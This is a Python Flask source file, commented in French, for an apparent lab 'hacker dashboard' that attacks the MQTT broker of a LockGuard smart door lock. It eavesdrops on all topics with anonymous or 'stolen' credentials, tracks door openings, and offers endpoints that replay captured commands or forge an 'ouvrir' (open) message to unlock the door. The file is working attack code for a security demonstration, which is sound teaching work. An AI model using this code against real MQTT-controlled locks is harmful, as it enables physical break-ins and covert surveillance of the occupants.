"""Dashboard du HACKER : simulation des attaques MQTT (écoute, forge, rejeu).
À utiliser uniquement sur ton propre système LockGuard."""

import json
import os
import threading
from collections import deque
from datetime import datetime
from pathlib import Path

import paho.mqtt.client as mqtt
from dotenv import load_dotenv
from flask import Flask, jsonify, render_template

load_dotenv(Path(__file__).parent / ".env")

BROKER_HOTE = "192.168.1.12"
BROKER_PORT = 1883
TOPIC_ECOUTE = "#"
TOPIC_CMD = "lockguard/porte/cmd"

# Identifiants obtenus par le hacker (vides = tentative anonyme)
ECOUTE_USER  = os.environ.get("HACKER_ECOUTE_USER") or None
ECOUTE_MDP   = os.environ.get("HACKER_ECOUTE_MDP") or None
ATTAQUE_USER = os.environ.get("HACKER_ATTAQUE_USER") or None
ATTAQUE_MDP  = os.environ.get("HACKER_ATTAQUE_MDP") or None

app = Flask(__name__)
verrou = threading.Lock()

connexions = {
    "ecoute":  {"etat": "en_cours", "detail": "Connexion en cours..."},
    "attaque": {"etat": "en_cours", "detail": "Connexion en cours..."},
}
messages = deque(maxlen=100)
captures = []
renseignements = {"etat_porte": "inconnu", "esp32": "inconnu",
                  "nb_ouvertures": 0, "derniere_ouverture": "-"}


def maintenant() -> str:
    return datetime.now().strftime("%H:%M:%S")


# ---------------- Callbacks MQTT (userdata = rôle : "ecoute" ou "attaque") ----------------
def on_connect(client, role, flags, reason_code, properties):
    user = ECOUTE_USER if role == "ecoute" else ATTAQUE_USER
    with verrou:
        if reason_code.is_failure:
            connexions[role].update(etat="refuse", detail=f"REFUSEE par le broker : {reason_code}")
            return
        if user:
            connexions[role].update(etat="ok", detail=f"Connecte avec le compte VOLE « {user} »")
        else:
            connexions[role].update(etat="ok", detail="Connexion ANONYME acceptee")
    if role == "ecoute":
        client.subscribe(TOPIC_ECOUTE)


def on_disconnect(client, role, flags, reason_code, properties):
    with verrou:
        if connexions[role]["etat"] == "ok":
            connexions[role].update(etat="perdu", detail=f"Deconnecte : {reason_code}")


def on_message(client, role, msg):
    texte = msg.payload.decode(errors="replace")
    heure = maintenant()
    with verrou:
        messages.appendleft({"heure": heure, "topic": msg.topic,
                             "contenu": texte, "retenu": msg.retain})
        if msg.topic.endswith("/cmd"):
            for c in captures:
                if c["topic"] == msg.topic and c["contenu"] == texte:
                    c["vu"] += 1
                    c["heure"] = heure
                    break
            else:
                captures.append({"id": len(captures), "heure": heure, "topic": msg.topic,
                                 "contenu": texte, "vu": 1})
        elif msg.topic.endswith("/etat"):
            renseignements["etat_porte"] = texte
            if texte == "ouverture":
                renseignements["nb_ouvertures"] += 1
                renseignements["derniere_ouverture"] = heure
        elif msg.topic.endswith("/status"):
            renseignements["esp32"] = texte


def creer_client(role: str, user: str | None, mdp: str | None) -> mqtt.Client:
    client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2,
                         client_id=f"hacker-{role}", userdata=role)
    if user:
        client.username_pw_set(user, mdp)
    client.on_connect = on_connect
    client.on_disconnect = on_disconnect
    if role == "ecoute":
        client.on_message = on_message
    client.connect_async(BROKER_HOTE, BROKER_PORT)
    client.loop_start()
    return client


client_ecoute  = creer_client("ecoute",  ECOUTE_USER,  ECOUTE_MDP)
client_attaque = creer_client("attaque", ATTAQUE_USER, ATTAQUE_MDP)


def publier(contenu: str) -> tuple[bool, str]:
    if not client_attaque.is_connected():
        return False, "Impossible : la connexion d'attaque n'est pas acceptee par le broker"
    client_attaque.publish(TOPIC_CMD, contenu, qos=1)
    return True, f"[{maintenant()}] Envoye sur {TOPIC_CMD} : {contenu}"


# ---------------- Routes ----------------
@app.route("/")
def index():
    return render_template("hacker.html", broker=f"{BROKER_HOTE}:{BROKER_PORT}")


@app.route("/api/donnees")
def api_donnees():
    with verrou:
        return jsonify(connexions=connexions, messages=list(messages),
                       captures=captures, renseignements=renseignements)


@app.post("/api/rejouer/<int:capture_id>")
def rejouer(capture_id: int):
    with verrou:
        if capture_id >= len(captures):
            return jsonify(ok=False, detail="Capture inconnue"), 404
        contenu = captures[capture_id]["contenu"]
    ok, detail = publier(contenu)            # copie EXACTE du message capturé
    return jsonify(ok=ok, detail="REJEU " + detail)


@app.post("/api/forger")
def forger():
    ok, detail = publier(json.dumps({"cmd": "ouvrir"}))   # message fabriqué de toutes pièces
    return jsonify(ok=ok, detail="FORGE " + detail)


if __name__ == "__main__":
    app.run(host="127.0.0.1", port=5001, debug=True, use_reloader=False)